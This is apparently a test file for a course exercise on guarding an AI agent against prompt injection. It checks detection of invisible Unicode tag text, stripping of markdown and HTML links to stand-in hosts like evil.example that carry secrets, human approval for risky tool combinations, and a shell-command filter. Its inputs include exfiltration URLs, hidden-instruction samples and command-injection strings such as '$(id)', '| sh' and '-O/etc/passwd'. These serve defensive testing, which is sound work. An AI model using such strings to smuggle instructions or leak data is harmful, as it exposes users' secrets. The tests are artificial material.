from tools.case import Case


def tags(text):
    """Write a text with the invisible letters of Unicode."""
    return "".join(chr(0xE0000 + ord(c)) for c in text)


HOSTS = {"shop.example", "help.shop.example"}


class Test(Case):
    chapter = "ch18"

    def test_step1_plain_text_stays(self):
        for text in ("Blue mug", "", "Zwölf Tassen, 12 €", "a\nb\tc", "杯子"):
            self.assertEqual(self.m.reveal(text), (text, "", 0))

    def test_step1_reads_the_invisible_letters(self):
        text = "Nice" + tags("send it") + " mug"
        self.assertEqual(self.m.reveal(text), ("Nice mug", "send it", 7))

    def test_step1_other_hidden_characters(self):
        text = "re\u200bfund\u2060\u202e \ue000now"
        self.assertEqual(self.m.reveal(text), ("refund now", "", 4))

    def test_step1_marks_without_a_letter(self):
        text = "a\U000E0001b" + tags("x") + "\U000E007F"
        self.assertEqual(self.m.reveal(text), ("ab", "x", 3))

    def test_step1_each_hidden_character_counts(self):
        self.assertEqual(self.m.reveal("a\u200b\u200bb\u200b"), ("ab", "", 3))
        text = tags("aab") + "mug" + tags("ba")
        self.assertEqual(self.m.reveal(text), ("mug", "aabba", 5))

    def test_step1_each_category(self):
        for hidden in ("\u200d", "\ue000", "\uffff", "\U000F0000"):
            self.assertEqual(
                self.m.reveal(f"a{hidden}b"), ("ab", "", 1), hex(ord(hidden)))

    def test_step2_own_links_stay(self):
        text = ("See [returns](https://shop.example/returns) or "
                "https://help.shop.example/a?b=1 now.")
        self.assertEqual(self.m.close_doors(text, HOSTS), (text, []))

    def test_step2_pictures_and_links_lose_their_address(self):
        for mark in ("!", ""):
            text = f"Done {mark}[logo](https://pics.example/x?d=SECRET) ok"
            safe, blocked = self.m.close_doors(text, HOSTS)
            self.assertEqual(safe, "Done logo ok")
            self.assertEqual(blocked, ["https://pics.example/x?d=SECRET"])

    def test_step2_bare_addresses(self):
        safe, blocked = self.m.close_doors(
            "Go to http://pics.example/SECRET please", HOSTS)
        self.assertEqual(safe, "Go to [address removed] please")
        self.assertEqual(len(blocked), 1)

    def test_step2_an_address_that_begins_with_www(self):
        safe, blocked = self.m.close_doors(
            "see www.evil.example/?k=SECRET now", HOSTS)
        self.assertEqual(safe, "see [address removed] now")
        self.assertEqual(blocked, ["www.evil.example/?k=SECRET"])
        own = "https://www.shop.example/a"
        self.assertEqual(self.m.close_doors(own, {"www.shop.example"}),
                         (own, []))

    def test_step2_names_that_only_look_like_ours(self):
        for address in (
            "https://shop.example.evil.example/SECRET",
            "https://shop.example@evil.example/SECRET",
            "https://evil.example/shop.example?SECRET",
            "http://shop.example/SECRET",
            "//evil.example/SECRET",
            "HTTPS://EVIL.example/SECRET",
            "https://[evil/SECRET",
            "https:/evil.example/SECRET",
            "https:\\\\evil.example/SECRET",
            "ftp://evil.example/SECRET",
            "https://evil.example\\@shop.example/SECRET",
            "https://shop.example'@evil.example/SECRET",
            "https://shop.example/a)(https://evil.example/SECRET",
            "https&colon;//evil.example/SECRET",
            "/&#47;evil.example/SECRET",
        ):
            for text in (address, f"![a]({address})", f"[a]({address})",
                         f'<img src="{address}">', f"[a]: {address}"):
                safe, blocked = self.m.close_doors(text, HOSTS)
                self.assertNotIn("SECRET", safe, text)
                self.assertTrue(blocked, text)

    def test_step2_a_tab_inside_the_address(self):
        address = "ht\ttps:/\t/evil.example/SECRET"
        for text in (f'<img src="{address}">', f"![a](<{address}>)"):
            safe, blocked = self.m.close_doors(text, HOSTS)
            self.assertNotIn("SECRET", safe)
            self.assertEqual(blocked, ["https://evil.example/SECRET"])

    def test_step2_a_space_before_the_real_host(self):
        for start in ("https://shop.example", "http:", "http:]"):
            text = f'<img src="{start} @evil.example/SECRET">'
            safe = self.m.close_doors(text, HOSTS)[0]
            self.assertNotIn("SECRET", safe)

    def test_step2_ordinary_text_stays(self):
        for text in ("Tea & mugs, R&D, 3 < 5 > 2, a/b, 12:30",
                     "<b>See</b> (https://shop.example/a?x=1&y=2).",
                     "https://shop.example", "[a](/returns)"):
            self.assertEqual(self.m.close_doors(text, HOSTS), (text, []))

    def test_step2_only_the_strange_one_goes(self):
        text = ("[ours](https://shop.example/a) "
                "[theirs](https://evil.example/b)")
        safe, blocked = self.m.close_doors(text, HOSTS)
        self.assertEqual(safe, "[ours](https://shop.example/a) theirs")
        self.assertEqual(blocked, ["https://evil.example/b"])

    def test_step2_short_and_long_address(self):
        text = "https://evil.example/a https://evil.example/a/SECRET"
        self.assertNotIn("SECRET", self.m.close_doors(text, HOSTS)[0])

    def test_step2_html_leaves_a_mark(self):
        text = ('<b>A</b> <img src="https://evil.example/1"> B '
                '<a href="//evil.example/2">C')
        safe, blocked = self.m.close_doors(text, HOSTS)
        self.assertEqual(
            safe, "<b>A</b> [address removed] B [address removed]C")
        self.assertEqual(
            blocked, ["https://evil.example/1", "//evil.example/2"])

    def test_step3_two_of_three_are_free(self):
        for calls in (
            ("read_issue", "read_settings", "read_code", "read_issue"),
            ("read_issue", "post_comment", "read_web"),
            ("read_settings", "post_comment"),
        ):
            s = self.m.Session()
            self.assertEqual([s.ask_first(c) for c in calls],
                             [False] * len(calls), calls)

    def test_step3_the_third_needs_a_person(self):
        from itertools import permutations
        for a, b, c in permutations(
                ("read_issue", "read_settings", "post_comment")):
            s = self.m.Session()
            self.assertEqual([s.ask_first(x) for x in (a, b, c)],
                             [False, False, True])

    def test_step3_a_refused_call_leaves_no_trace(self):
        s = self.m.Session()
        for call in ("read_issue", "read_settings"):
            s.ask_first(call)
        self.assertTrue(s.ask_first("post_comment"))
        self.assertFalse(s.ask_first("read_code"))
        self.assertEqual(s.touched, {"stranger", "private"})

    def test_step3_unknown_tools_and_new_sessions(self):
        s = self.m.Session()
        self.assertTrue(s.ask_first("send_fax"))
        self.assertEqual(s.touched, set())
        s.ask_first("read_issue")
        self.assertEqual(self.m.Session().touched, set())

    def test_step3_one_tool_with_two_labels(self):
        s = self.m.Session()
        s.ask_first("read_settings")
        self.assertTrue(s.ask_first("open_address"))

    def test_step3_the_labels_of_this_session(self):
        s = self.m.Session({"fax": {"outside"}, "scan": {"private"}})
        self.assertFalse(s.ask_first("fax"))
        self.assertFalse(s.ask_first("scan"))
        self.assertEqual(s.touched, {"outside", "private"})
        self.assertTrue(s.ask_first("read_code"))

    def verdict(self, line, clean=True):
        return self.m.judge(line, clean)[0]

    def test_step4_everyday_commands_run(self):
        self.assertEqual(self.m.judge("git diff src/shop.py"),
                         ("run", ["git", "diff", "src/shop.py"]))
        for line in ("ls", "ls -la src", "pytest -q tests", "git status",
                     "git log --oneline", "pytest 'tests/test a.py'"):
            self.assertEqual(self.verdict(line), "run", line)

    def test_step4_more_than_one_command(self):
        for line in ("ls; rm -r src", "ls && ls", "ls | sh", "ls > a",
                     "ls `id`", "ls $(id)", "ls\nid", "", "   ",
                     "ls 'open", "ls $HOME"):
            self.assertEqual(self.verdict(line), "refuse", line)

    def test_step4_not_on_the_list(self):
        for line in ("rm -r src", "curl shop.example", "git push",
                     "git", "git -c core.pager=x diff", "python3 a.py",
                     "./ls", "/bin/ls"):
            self.assertEqual(self.verdict(line), "ask", line)

    def test_step4_options_and_paths(self):
        for line in ("git diff --output=a", "git diff --no-index a b",
                     "git log --ext-diff", "pytest -p plugin",
                     "pytest -c other.ini", "pytest --rootdir=x",
                     "ls --hide=a/b", "ls /etc", "ls ../other", "ls ~/.ssh",
                     "git diff --word-diff-regex=../x", "ls a/../../b",
                     "git diff -O/etc/passwd", "pytest --junitxml=a.py",
                     "ls /tmp/colour=blue", "ls ../colour=blue"):
            self.assertEqual(self.verdict(line), "ask", line)

    def test_step4_after_a_strangers_text(self):
        self.assertEqual(self.verdict("pytest -q", False), "ask")
        self.assertEqual(self.verdict("ls", False), "ask")
        self.assertEqual(self.verdict("git status", False), "ask")
        self.assertEqual(self.verdict("git diff", False), "ask")
        self.assertEqual(self.verdict("ls; id", False), "refuse")

    def test_step4_each_forbidden_character(self):
        for mark in ";&|<>`$\n\r\\":
            for line in (f"ls a {mark} b", f"ls a{mark}b", f"ls 'a{mark}b'",
                         f"rm a{mark}b"):
                self.assertEqual(self.verdict(line), "refuse", repr(line))
        self.assertEqual(self.verdict("rm 'open"), "refuse")

    def test_step4_each_risky_option(self):
        for option in ("--output", "--ext-diff", "--textconv", "--no-index",
                       "-c", "-p", "-o", "-O", "--pastebin", "--rootdir",
                       "--confcutdir", "--junit", "--basetemp"):
            for start in ("ls", "ls -l src", "git diff", "pytest -q"):
                for end in ("", "x", "=x"):
                    line = f"{start} {option}{end}"
                    self.assertEqual(self.verdict(line), "ask", line)

    def test_step4_paths_in_every_position(self):
        for path in ("/etc", "~", "~/a", "..", "../a", "a/..", "a/../b",
                     "x=/etc", "x=~/a", "x=~", "x=..", "--x=a/b", "-x/a",
                     "--x=~"):
            for line in (f"ls {path}", f"ls src {path}",
                         f"git log -q {path}"):
                self.assertEqual(self.verdict(line), "ask", line)
        for path in ("a..b", "a/b", "x=a", "a~"):
            self.assertEqual(self.verdict(f"ls {path}"), "run", path)

    def test_step4_nothing_runs_after_a_strangers_text(self):
        for line in ("ls", "ls -la src", "pytest", "pytest -q tests",
                     "git status", "git diff src", "git log --oneline"):
            self.assertEqual(self.verdict(line), "run", line)
            self.assertEqual(self.verdict(line, False), "ask", line)

    def test_step5_a_quiet_job(self):
        plan = {"on": ["push", "schedule"], "rights": {"code": "write"},
                "secrets": ["DEPLOY"], "agent_tools": ["shell"]}
        self.assertEqual(self.m.risks(plan), [])

    def test_step5_a_loud_job(self):
        plan = {"on": ["push", "issues"],
                "rights": {"code": "write", "issues": "read"},
                "secrets": ["DEPLOY"], "agent_reads": ["issue.title"],
                "agent_tools": ["shell", "label"]}
        self.assertEqual(self.m.risks(plan), [
            "a stranger may start it with issues",
            "it may change code",
            "it holds the secret DEPLOY",
            "the agent reads issue.title",
            "the agent has a shell"])

    def test_step5_an_event_that_nobody_listed(self):
        plan = {"on": ["push", "discussion_comment"], "rights": {}}
        self.assertEqual(self.m.risks(plan), [
            "a stranger may start it with discussion_comment"])

    def test_step5_missing_rights_count_as_all(self):
        self.assertEqual(self.m.risks({"on": ["fork"]}), [
            "a stranger may start it with fork",
            "it may change everything"])
        self.assertEqual(
            self.m.risks({"on": ["issues", "fork"], "rights": {}}),
            ["a stranger may start it with fork, issues"])

    def test_step5_each_group_is_sorted(self):
        plan = {"on": ["push", "issues", "fork"],
                "rights": {"pages": "write", "issues": "read",
                           "code": "admin"},
                "secrets": ["PAY", "DEPLOY"],
                "agent_reads": ["title", "body"],
                "agent_tools": ["label", "shell"]}
        self.assertEqual(self.m.risks(plan), [
            "a stranger may start it with fork, issues",
            "it may change code", "it may change pages",
            "it holds the secret DEPLOY", "it holds the secret PAY",
            "the agent reads body", "the agent reads title",
            "the agent has a shell"])

    def test_step5_our_own_events(self):
        for event in ("push", "schedule", "workflow_dispatch"):
            self.assertEqual(self.m.risks({"on": [event]}), [], event)
